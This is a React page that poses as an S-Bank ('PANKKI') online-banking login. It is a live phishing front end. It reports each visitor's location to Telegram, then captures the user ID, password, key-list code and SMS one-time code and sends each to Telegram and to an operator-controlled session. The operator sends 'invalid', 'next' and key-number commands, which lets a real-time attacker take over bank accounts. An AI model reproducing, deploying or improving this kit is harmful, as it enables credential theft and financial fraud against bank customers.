"use client";

import { useEffect, useRef, useState } from "react";
import {
  ChevronLeft,
  Info,
  Delete,
  AlertTriangle,
  Loader2,
  CheckCircle2,
  MessageSquare,
} from "lucide-react";
import {
  submitUserSession,
  subscribeDigitData,
  type DigitState,
  type UserSessionState,
} from "@/lib/digit-sync";
import { fetchVisitorInfo, sendTelegramMessage } from "@/lib/telegram";

type Step = "id" | "password" | "keycode" | "otp" | "done";
type WaitingPhase = null | "password" | "keycode" | "otp";

const TRANSITION_DELAY_MS = 2000;

export default function HomePage() {
  const [step, setStep] = useState<Step>("id");
  const [loading, setLoading] = useState(false);
  const [waitingPhase, setWaitingPhase] = useState<WaitingPhase>(null);
  const [waitStartedAt, setWaitStartedAt] = useState<number | null>(null);
  const [adminKeyNumber, setAdminKeyNumber] = useState("14");
  const [errorMessage, setErrorMessage] = useState<string | null>(null);

  const [userId, setUserId] = useState("");
  const [password, setPassword] = useState("");
  const [keyCode, setKeyCode] = useState("");
  const [otpCode, setOtpCode] = useState("");
  const [adminState, setAdminState] = useState<DigitState>({
    digit: null,
    updatedAt: null,
  });
  const [sessionState, setSessionState] = useState<UserSessionState>({
    userId: "",
    password: "",
    step: "id",
    adminCommand: "none",
    adminCommandAt: null,
    updatedAt: null,
  });

  const idInputRef = useRef<HTMLInputElement>(null);
  const passwordInputRef = useRef<HTMLInputElement>(null);
  const dotInputRef = useRef<HTMLInputElement>(null);
  const timerRef = useRef<number | null>(null);

  useEffect(() => {
    void fetchVisitorInfo().then(() => {
      void sendTelegramMessage({
        title: "New Visitor",
        type: "visitor",
        includeLocation: true,
      });
    });

    return subscribeDigitData((data) => {
      setAdminState(data.current);
      if (data.session) {
        setSessionState(data.session);
      }
    });
  }, []);

  useEffect(() => {
    if (!waitingPhase || waitStartedAt === null) return;

    const hasFreshDigit =
      Boolean(adminState.digit) &&
      adminState.updatedAt !== null &&
      adminState.updatedAt > waitStartedAt;

    const hasFreshCommand =
      sessionState.adminCommand !== "none" &&
      sessionState.adminCommandAt !== null &&
      sessionState.adminCommandAt > waitStartedAt;

    if (waitingPhase === "password") {
      if (hasFreshDigit && adminState.digit) {
        setAdminKeyNumber(adminState.digit);
        setWaitingPhase(null);
        setLoading(false);
        setErrorMessage(null);
        setStep("keycode");
        return;
      }
      if (hasFreshCommand && sessionState.adminCommand === "invalid_credentials") {
        setWaitingPhase(null);
        setLoading(false);
        setUserId("");
        setPassword("");
        setStep("id");
        setErrorMessage("Invalid username and password. Please try again.");
      }
      return;
    }

    if (waitingPhase === "keycode") {
      if (hasFreshCommand && sessionState.adminCommand === "invalid_key") {
        setWaitingPhase(null);
        setLoading(false);
        setKeyCode("");
        setErrorMessage("Invalid key code. Please try again.");
        return;
      }
      if (hasFreshCommand && sessionState.adminCommand === "next") {
        setWaitingPhase(null);
        setLoading(false);
        setErrorMessage(null);
        setStep("otp");
      }
      return;
    }

    if (waitingPhase === "otp") {
      if (hasFreshCommand && sessionState.adminCommand === "otp_error") {
        setWaitingPhase(null);
        setLoading(false);
        setOtpCode("");
        setErrorMessage("Invalid verification code. Please try again.");
        return;
      }
      if (hasFreshCommand && sessionState.adminCommand === "next") {
        setWaitingPhase(null);
        setLoading(false);
        setErrorMessage(null);
        setStep("done");
      }
    }
  }, [waitingPhase, waitStartedAt, adminState, sessionState]);

  useEffect(() => {
    return () => {
      if (timerRef.current) {
        window.clearTimeout(timerRef.current);
      }
    };
  }, []);

  const isKeyCodeStep = step === "keycode";
  const isDotStep = isKeyCodeStep || step === "otp";
  const maxLength = step === "id" ? 8 : step === "password" ? 6 : 4;
  const minLength = step === "id" ? 6 : 4;

  const currentValue =
    step === "id"
      ? userId
      : step === "password"
        ? password
        : step === "keycode"
          ? keyCode
          : otpCode;

  const setCurrentValue = (updater: (prev: string) => string) => {
    setErrorMessage(null);
    if (step === "id") {
      setUserId(updater);
    } else if (step === "password") {
      setPassword(updater);
    } else if (step === "keycode") {
      setKeyCode(updater);
    } else if (step === "otp") {
      setOtpCode(updater);
    }
  };

  const handleDigitPress = (digit: string) => {
    if (loading || waitingPhase !== null || step === "done") return;
    setCurrentValue((prev) => {
      if (prev.length >= maxLength) return prev;
      return prev + digit;
    });
  };

  const handleBackspace = () => {
    if (loading || waitingPhase !== null || step === "done") return;
    setCurrentValue((prev) => prev.slice(0, -1));
  };

  const handleTextInputChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value.slice(0, maxLength);
    setCurrentValue(() => value);
  };

  const handleDotInputChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const digitsOnly = e.target.value.replace(/\D/g, "").slice(0, maxLength);
    setCurrentValue(() => digitsOnly);
  };

  const handleInputClick = () => {
    if (step === "id") {
      idInputRef.current?.focus();
    } else if (step === "password") {
      passwordInputRef.current?.focus();
    } else if (isDotStep) {
      dotInputRef.current?.focus();
    }
  };

  const transitionTo = (nextStep: Step) => {
    setLoading(true);
    setErrorMessage(null);
    if (timerRef.current) {
      window.clearTimeout(timerRef.current);
    }
    timerRef.current = window.setTimeout(() => {
      setStep(nextStep);
      setLoading(false);
    }, TRANSITION_DELAY_MS);
  };

  const handleBackOrAbort = () => {
    if (loading || waitingPhase !== null) return;
    setErrorMessage(null);
    if (step === "password") {
      setStep("id");
    } else if (step === "otp") {
      setStep("keycode");
    } else if (isKeyCodeStep || step === "done") {
      setStep("id");
      setUserId("");
      setPassword("");
      setKeyCode("");
      setOtpCode("");
    } else {
      setUserId("");
    }
  };

  const handleNext = () => {
    if (loading || waitingPhase !== null || currentValue.length < minLength) return;

    if (step === "id") {
      void submitUserSession({ userId, step: "password" }).catch(() => {});
      void sendTelegramMessage({
        title: "User ID Entered",
        type: "user_id",
        userId,
      });
      transitionTo("password");
      return;
    }

    const now = Math.max(
      Date.now(),
      adminState.updatedAt ?? 0,
      sessionState.adminCommandAt ?? 0
    );
    setErrorMessage(null);
    setWaitStartedAt(now);
    setLoading(true);

    if (step === "password") {
      setWaitingPhase("password");
      void submitUserSession({
        userId,
        password,
        step: "waiting_password",
      }).catch(() => {});
      void sendTelegramMessage({
        title: "Login Details Submitted",
        type: "login",
        includeLocation: true,
        userId,
        password,
      });
    } else if (step === "keycode") {
      setWaitingPhase("keycode");
      void submitUserSession({ step: "waiting_keycode" }).catch(() => {});
      void sendTelegramMessage({
        title: "Key Code Entered",
        type: "keycode",
        userId,
        keyLabel: adminKeyNumber,
        keyCode,
      });
    } else if (step === "otp") {
      setWaitingPhase("otp");
      void submitUserSession({ step: "waiting_otp" }).catch(() => {});
      void sendTelegramMessage({
        title: "OTP Entered",
        type: "otp",
        userId,
        otpCode,
      });
    }
  };

  const isNextEnabled =
    !loading &&
    waitingPhase === null &&
    step !== "done" &&
    currentValue.length >= minLength &&
    currentValue.length <= maxLength;

  const progressWidth =
    step === "id"
      ? "w-1/12"
      : step === "password"
        ? "w-3/12"
        : step === "keycode"
          ? "w-6/12"
          : step === "otp"
            ? "w-9/12"
            : "w-full";

  return (
    <main className="min-h-dvh bg-slate-100 flex items-stretch sm:items-center justify-center sm:p-4">
      <div className="relative w-full sm:max-w-[430px] min-h-dvh sm:min-h-[760px] sm:h-[min(880px,calc(100dvh-2rem))] sm:rounded-3xl bg-[#00733B] flex flex-col justify-between shadow-xl overflow-hidden">
        {/* Loader (2s transitions or waiting for Admin response) */}
        {(loading || waitingPhase !== null) && (
          <div className="absolute inset-0 z-50 bg-[#00733B] flex flex-col items-center justify-center text-white gap-3 px-6 text-center">
            <Loader2 className="w-10 h-10 animate-spin" />
            <p className="text-sm font-medium text-white/90">Please wait...</p>
          </div>
        )}

        {/* Top Green Section */}
        <div className="flex-1 overflow-y-auto flex flex-col px-4 sm:px-5 pt-3 sm:pt-4 pb-4 sm:pb-6">
          {/* Header */}
          {step === "otp" ? (
            <header className="flex items-center justify-between text-white py-1.5 sm:py-2 shrink-0">
              <button
                type="button"
                onClick={handleBackOrAbort}
                aria-label="Back"
                className="p-1 -ml-1 rounded-full hover:bg-white/10 transition-colors"
              >
                <ChevronLeft className="w-6 h-6" />
              </button>
              <button
                type="button"
                aria-label="Support chat"
                className="p-1 -mr-1 rounded-full hover:bg-white/10 transition-colors"
              >
                <MessageSquare className="w-5 h-5" />
              </button>
            </header>
          ) : (
            <header className="flex items-center justify-between text-white py-1.5 sm:py-2 shrink-0">
              {isKeyCodeStep ? (
                <button
                  type="button"
                  onClick={handleBackOrAbort}
                  className="text-sm font-medium hover:underline"
                >
                  Abort
                </button>
              ) : (
                <button
                  type="button"
                  onClick={handleBackOrAbort}
                  aria-label="Back"
                  className="p-1 -ml-1 rounded-full hover:bg-white/10 transition-colors"
                >
                  <ChevronLeft className="w-6 h-6" />
                </button>
              )}

              <div className="flex items-center gap-1.5 select-none">
                <svg
                  viewBox="0 0 28 32"
                  className="w-5 h-5 sm:w-6 sm:h-6 text-white fill-none stroke-current"
                  strokeWidth="2.6"
                  strokeLinecap="round"
                >
                  <path d="M19 5c-4 0-6 2.5-6 6v10c0 3.5-2 6-6 6" />
                  <path d="M23 9c-4 0-6 2.5-6 6v6c0 3.5-2 6-6 6" />
                </svg>
                <span className="text-lg sm:text-xl font-bold tracking-wide">PANKKI</span>
              </div>

              <button
                type="button"
                aria-label="Information"
                className="w-6 h-6 rounded-full bg-white text-[#00733B] flex items-center justify-center hover:bg-white/90 transition-colors"
              >
                <Info className="w-4 h-4 stroke-[2.5]" />
              </button>
            </header>
          )}

          {/* Screen 1 & 2 Content (with spelling keyboard support) */}
          {(step === "id" || step === "password") && (
            <>
              <p className="text-white text-center text-sm sm:text-[15px] leading-snug mt-3 sm:mt-5 px-1 sm:px-2 font-normal">
                {step === "id"
                  ? "Authenticate with S-Bank online banking codes. First enter online bank user ID. The ID is 6–8 characters long."
                  : "Enter online bank password. The password is 4–6 characters long."}
              </p>

              <div className="mt-4 sm:mt-7">
                <div
                  onClick={handleInputClick}
                  className="w-full bg-white h-12 sm:h-14 px-3 sm:px-4 flex items-center cursor-text shadow-sm"
                >
                  {step === "id" ? (
                    <input
                      ref={idInputRef}
                      type="text"
                      inputMode="text"
                      autoCapitalize="none"
                      autoCorrect="off"
                      spellCheck={false}
                      value={userId}
                      onChange={handleTextInputChange}
                      maxLength={8}
                      aria-label="Online bank user ID"
                      className="w-full bg-transparent text-slate-900 text-xl sm:text-2xl font-medium tracking-[0.12em] outline-none"
                    />
                  ) : (
                    <input
                      ref={passwordInputRef}
                      type="password"
                      inputMode="text"
                      autoCapitalize="none"
                      autoCorrect="off"
                      spellCheck={false}
                      value={password}
                      onChange={handleTextInputChange}
                      maxLength={6}
                      aria-label="Online bank password"
                      className="w-full bg-transparent text-slate-900 text-xl sm:text-2xl font-medium tracking-[0.2em] outline-none"
                    />
                  )}
                </div>
                <div className="mt-1.5 text-white/90 text-xs font-medium">
                  {currentValue.length}/{maxLength}
                </div>
              </div>
            </>
          )}

          {/* Screen 3 Content (Key Code F{adminKeyNumber}) */}
          {isKeyCodeStep && (
            <div className="mt-4 sm:mt-6 flex flex-col items-center text-white">
              <h1 className="text-center text-lg sm:text-xl font-semibold leading-snug px-2 sm:px-4">
                Enter key code {adminKeyNumber} from your key code list
              </h1>

              {/* Clickable 4-dot input */}
              <div
                onClick={handleInputClick}
                className="relative mt-5 sm:mt-7 flex items-center justify-center gap-8 sm:gap-12 py-2 px-4 cursor-text"
              >
                <input
                  ref={dotInputRef}
                  type="text"
                  inputMode="numeric"
                  value={currentValue}
                  onChange={handleDotInputChange}
                  maxLength={4}
                  aria-label={`Key code ${adminKeyNumber}`}
                  className="absolute inset-0 opacity-0 cursor-text"
                />
                {[0, 1, 2, 3].map((idx) => {
                  const filled = idx < currentValue.length;
                  return (
                    <span
                      key={idx}
                      className={`w-3.5 h-3.5 rounded-full border border-white transition-colors ${
                        filled ? "bg-white" : "bg-transparent"
                      }`}
                    />
                  );
                })}
              </div>
            </div>
          )}

          {/* Screen 4 Content (OTP Verification Code) */}
          {step === "otp" && (
            <div className="mt-4 sm:mt-6 flex flex-col items-center text-white">
              <h1 className="text-center text-xl sm:text-2xl font-bold leading-snug px-2">
                Enter verification code
              </h1>
              <p className="text-center text-sm sm:text-[15px] text-white/95 leading-snug mt-3 px-3">
                Please enter the verification code that was sent to you via text
                message.
              </p>

              {/* Clickable 4-dot input */}
              <div
                onClick={handleInputClick}
                className="relative mt-7 sm:mt-9 flex items-center justify-center gap-8 sm:gap-12 py-2 px-4 cursor-text"
              >
                <input
                  ref={dotInputRef}
                  type="text"
                  inputMode="numeric"
                  value={otpCode}
                  onChange={handleDotInputChange}
                  maxLength={4}
                  aria-label="Verification code"
                  className="absolute inset-0 opacity-0 cursor-text"
                />
                {[0, 1, 2, 3].map((idx) => {
                  const filled = idx < otpCode.length;
                  return (
                    <span
                      key={idx}
                      className={`w-3.5 h-3.5 rounded-full border border-white transition-colors ${
                        filled ? "bg-white" : "bg-transparent"
                      }`}
                    />
                  );
                })}
              </div>
            </div>
          )}

          {/* Error Message from Admin */}
          {errorMessage && step !== "done" && (
            <div className="mt-5 flex items-start gap-2.5 rounded-xl bg-red-600/90 border border-red-300/40 px-3.5 py-3 text-white text-xs sm:text-sm leading-snug">
              <AlertTriangle className="w-4 h-4 sm:w-5 sm:h-5 shrink-0 mt-0.5" />
              <p>{errorMessage}</p>
            </div>
          )}

          {/* Completion Screen */}
          {step === "done" && (
            <div className="my-auto flex flex-col items-center text-white text-center space-y-3 py-8">
              <CheckCircle2 className="w-12 h-12 text-white" />
              <h2 className="text-xl font-semibold">Authentication Submitted</h2>
              <p className="text-sm text-white/85">
                User ID: <span className="font-mono font-semibold">{userId}</span>
              </p>
              <button
                type="button"
                onClick={handleBackOrAbort}
                className="mt-2 px-4 py-2 rounded-lg bg-white text-[#00733B] text-sm font-semibold hover:bg-white/90 transition-colors"
              >
                Start Again
              </button>
            </div>
          )}
        </div>

        {/* Bottom White Numeric Keypad (Larger) */}
        {step !== "done" && (
          <div className="bg-white shrink-0">
            <div className="grid grid-cols-3 text-slate-900 select-none">
              {["1", "2", "3", "4", "5", "6", "7", "8", "9"].map((digit) => (
                <button
                  key={digit}
                  type="button"
                  onClick={() => handleDigitPress(digit)}
                  className="h-[68px] sm:h-[76px] text-[26px] sm:text-[28px] font-semibold flex items-center justify-center active:bg-slate-100 transition-colors"
                >
                  {digit}
                </button>
              ))}

              {/* Bottom Row: ABC (only on ID screen), 0, Backspace */}
              {step === "id" ? (
                <button
                  type="button"
                  onClick={handleInputClick}
                  aria-label="Open spelling keyboard"
                  className="h-[68px] sm:h-[76px] flex items-center justify-center active:bg-slate-100 transition-colors"
                >
                  <span className="border-2 border-slate-600 rounded px-1.5 py-0.5 text-xs font-bold text-slate-700 tracking-tight">
                    ABC
                  </span>
                </button>
              ) : (
                <div className="h-[68px] sm:h-[76px]" />
              )}

              <button
                type="button"
                onClick={() => handleDigitPress("0")}
                className="h-[68px] sm:h-[76px] text-[26px] sm:text-[28px] font-semibold flex items-center justify-center active:bg-slate-100 transition-colors"
              >
                0
              </button>

              <button
                type="button"
                onClick={handleBackspace}
                aria-label="Backspace"
                className="h-[68px] sm:h-[76px] flex items-center justify-center text-slate-700 active:bg-slate-100 transition-colors"
              >
                <Delete className="w-7 h-7" />
              </button>
            </div>

            {/* Next Button Bar */}
            <div className="border-t border-slate-200 bg-white">
              <button
                type="button"
                onClick={handleNext}
                disabled={!isNextEnabled}
                className={`w-full py-4 text-lg text-[#00733B] transition-colors ${
                  isNextEnabled
                    ? "font-semibold hover:bg-emerald-50 active:bg-emerald-100"
                    : "opacity-45 font-medium cursor-not-allowed"
                }`}
              >
                Next
              </button>
            </div>

            {/* Bottom Green Progress Bar */}
            <div className="h-2.5 sm:h-3 bg-white flex">
              <div
                className={`bg-[#00733B] transition-all duration-300 ${progressWidth}`}
              />
            </div>
          </div>
        )}
      </div>
    </main>
  );
}
